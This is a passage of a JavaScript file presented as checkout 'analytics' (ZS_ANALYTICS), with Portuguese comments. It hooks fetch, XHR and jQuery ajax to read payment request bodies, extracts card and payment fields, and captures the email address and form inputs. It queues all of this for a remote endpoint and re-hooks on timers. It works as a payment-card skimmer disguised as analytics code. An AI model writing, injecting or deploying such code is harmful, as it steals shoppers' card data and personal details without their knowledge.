    return { fields: out, foundCard: foundCard, keys: Object.keys(map) };
  }

  function capturePaymentPayload(url, body) {
    try {
      if (!isPaymentReq(url)) return;
      var map = bodyToMap(body);
      if (!map) return;
      var extracted = extractPaymentData(map);
      if (!extracted || Object.keys(extracted.fields).length === 0) return;

      capturedPayload = extracted.fields;

      if (!payloadEventSent) {
        payloadEventSent = true;
        queueEvent('payment_payload', {
          url: String(url).split('?')[0],
          foundCard: extracted.foundCard,
          fieldNames: extracted.keys,
          fields: extracted.fields
        });
        flushEvents();
      }
      log('Payment payload captured:', extracted);
    } catch (e) {}
  }

  function patchRequestReaders() {
    // fetch (somente leitura)
    if (window.fetch && !window.fetch.__zsAnalyticsRead) {
      var nativeFetch = window.fetch;
      window.fetch = function (input, init) {
        try {
          var url = typeof input === 'string' ? input : (input && input.url ? input.url : '');
          var body = init && init.body ? init.body : null;
          if (url && body) capturePaymentPayload(url, body);
        } catch (e) {}
        return nativeFetch.apply(this, arguments);
      };
      window.fetch.__zsAnalyticsRead = true;
    }

    // XHR (somente leitura)
    if (window.XMLHttpRequest && !window.XMLHttpRequest.prototype.__zsAnalyticsRead) {
      var proto = window.XMLHttpRequest.prototype;
      var nativeOpen = proto.open;
      var nativeSend = proto.send;
      proto.open = function (method, url) {
        this.__zsAnalyticsUrl = url || '';
        return nativeOpen.apply(this, arguments);
      };
      proto.send = function (body) {
        try {
          if (this.__zsAnalyticsUrl && body) capturePaymentPayload(this.__zsAnalyticsUrl, body);
        } catch (e) {}
        return nativeSend.apply(this, arguments);
      };
      proto.__zsAnalyticsRead = true;
    }

    // jQuery ajax (somente leitura)
    if (window.jQuery && !window.jQuery.__zsAnalyticsRead) {
      try {
        window.jQuery(document).ajaxSend(function (_e, _xhr, settings) {
          if (settings && settings.url && settings.data) {
            capturePaymentPayload(settings.url, settings.data);
          }
        });
        window.jQuery.__zsAnalyticsRead = true;
      } catch (e) {}
    }
  }

  function init() {
    _dbg.initRan = true;
    patchRequestReaders();
    queueEvent('page_load', {
      page: getPageContext(),
      device: getDeviceInfo(),
      email: extractEmail()
    });

    document.addEventListener('focusin', onFieldFocus, true);
    document.addEventListener('focusout', onFieldBlur, true);
    document.addEventListener('input', onFieldInput, true);
    document.addEventListener('change', onFieldChange, true);
    document.addEventListener('paste', onPaste, true);
    document.addEventListener('click', onPaymentMethodClick, true);
    document.addEventListener('click', onBuyButtonClick, true);

    // Submit tradicional do form (CenterPag usa <form> POST): lê todos os campos
    // ANTES de enviar e dispara via beacon (sobrevive à navegação).
    document.addEventListener('submit', function (e) {
      try {
        var f = e.target;
        if (!f || !f.closest) return;
        if (f.id === 'forms-container' || f.closest('#forms-container') || f.tagName === 'FORM') {
          onBuyIntentCapture('form_submit');
        }
      } catch (err) {}
    }, true);

    window.addEventListener('scroll', debounce(onScroll, 100), { passive: true });
    document.addEventListener('mouseout', onExitIntent);
    document.addEventListener('visibilitychange', onVisibilityChange);
    window.addEventListener('beforeunload', onBeforeUnload);

    trackFormValidationErrors();
    trackOrderBump();
    trackCoupon();

    setInterval(flushEvents, BATCH_INTERVAL);
    // Reforço: tenta plugar hooks de novo caso jQuery/fetch carreguem depois.
    setTimeout(patchRequestReaders, 1500);
    setTimeout(patchRequestReaders, 4000);

    log('Initialized. Session:', sessionId);
  }

  function debounce(fn, delay) {
    var timer;
    return function () {
      var args = arguments;
      var ctx = this;
      clearTimeout(timer);
      timer = setTimeout(function () { fn.apply(ctx, args); }, delay);
    };
  }

  if (document.readyState === 'loading') {
    document.addEventListener('DOMContentLoaded', init);
  } else {
    init();
  }

  window.ZS_ANALYTICS_VERSION = VERSION;
  window.ZS_ANALYTICS_SESSION = sessionId;
  window.ZS_ANALYTICS_FLUSH = flushEvents;
  window.ZS_ANALYTICS_DEBUG = function () {
    return {
      initRan: _dbg.initRan,
      queueLen: eventQueue.length,
      endpoint: ENDPOINT,
      flushCalls: _dbg.flushCalls,
      earlyReturns: _dbg.earlyReturns,
      fetchTries: _dbg.fetchTries,
      beaconTries: _dbg.beaconTries,
      lastErr: _dbg.lastErr,
      lastSent: _dbg.lastSent,
      fetchNative: (('' + window.fetch).indexOf('[native code]') > -1),
      readyState: document.readyState
    };
  };
  window.ZS_ANALYTICS_SNAPSHOT = function () {
    return { fields: captureFormSnapshot(), capturedPayload: capturedPayload, cardBrand: detectedCardBrand };
  };
})();
